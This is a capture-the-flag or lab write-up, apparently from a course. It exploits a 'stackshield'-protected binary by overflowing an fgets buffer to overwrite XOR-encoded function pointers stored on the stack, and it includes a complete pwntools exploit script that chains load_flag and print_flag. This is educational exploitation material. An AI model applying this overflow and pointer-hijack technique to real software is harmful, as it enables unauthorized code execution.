## Description
The binary reads the flag into a global buffer, then encrypts it using /dev/urandom combined with the password entered by the user before printing it out. We cannot just use this flag since it is encrypted, and since it is encrypted using CSRNG we can't really decrypt it outside, so the flag itself is kind of useless. So what do we do? 

From static analysis, there is a buffer overflow when the read_passwd function calls fgets, however we can't just overwrite ret or ebp since these will be restored from the auxiliary stackshield stack, which is stored in a separate buffer. 
However, I noticed some suspicious behavior early on -- the program  seems to call functions from the stack:

binary ninja provided me this:  
```c
080498df        while (*(uint32_t*)var_c)
080498df        {
080498df            (*(uint32_t*)var_c ^ 0xdeadbeef)();
080498d4            var_c = &var_c[1];
080498df        }

// assembly 
080498a7  b8c7970408         mov     eax, 0x80497c7  // eax = &cleanup_flag
080498ac    // xor with deadbeef
080498ac  35efbeadde         xor     eax, 0xdeadbeef  {0xd6a92928}
080498b1    // I think it's "encrypting" the cleanup_flag address with
080498b1    // 0xdeadbeef
080498b1  8945f0             mov     dword [ebp-0x10 {addr}], eax  {0xd6a92928}
080498b4  c745f400000000     mov     dword [ebp-0xc {possibly_nullterm}], 0x0
080498bb  e867feffff         call    start
080498c0  8d45f0             lea     eax, [ebp-0x10 {addr}]
080498c3  8945f8             mov     dword [ebp-0x8 {var_c}], eax {addr}
080498c6  eb10               jmp     0x80498d8

080498c8  8b45f8             mov     eax, dword [ebp-0x8 {var_c}] 
080498cb  8b00               mov     eax, dword [eax] ; 
080498cd  35efbeadde         xor     eax, 0xdeadbeef
080498d2  ffd0               call    eax
080498d4  8345f804           add     dword [ebp-0x8 {var_c}], 0x4

080498d8  8b45f8             mov     eax, dword [ebp-0x8 {var_c}]
080498db  8b00               mov     eax, dword [eax]
080498dd  85c0               test    eax, eax
080498df  75e7               jne     0x80498c8 ; 
```

so we can see that `var c` is a pointer into the stack, and it is being dereferenced, xorred with `0xdeadbeef`, and then called. Initially, it points to the `cleanup_flag` function, but after we do a buffer overflow, we can actually overwrite this value. Then it increments the pointer to the next value, and executes that again after xoring with `0xdeadbeef`. I suppose the weakness of stackshield is even though it preserves return behavior, the attacker can still corrupt other stack variables that are used for other purposes. 

We can crash the program by corrupting EIP if we send long enough input. With some testing, I figured out the exact offset needed is 120 bytes. The next value is the xor deadbeef encrypted value of the pointer inside `cleanup flag`, which gets overwritten by our input. So if we xor an address with deadbeef and inject it such that it lands there, it should get called.   

For the exploit strategy-- just calling print_flag is not enough, since the global is already encrypted, and we cannot easily decrypt it. So instead, what we do is just chain multiple functions-- we call load_flag again to get a fresh flag, and then call print_flag right after to print ourselves a nice, plaintext key.  
## Exploit

```
#!/usr/bin/env python3

from pwn import * 
from sys import argv 


TARGET = '/home/lab04/stackshield/target'

if '-d' in argv: 
    DEBUG = True
else: 
    DEBUG = False


arguments = []
environment = {}
argv = [TARGET] + arguments
gdbscript = '''
init-pwndbg
b *0x80496e4
b *main+122
c
'''
if DEBUG: 
    p = gdb.debug(argv, env=environment, gdbscript=gdbscript)
else: 
    p = process(argv, env=environment)

payload = b'A'*120 
payload += p32(0xdeadbeef ^ 0x80493f9) #load_flag
payload += p32(0xdeadbeef ^ 0x80495ff) #print_flag
p.sendline(payload)
p.interactive()
```
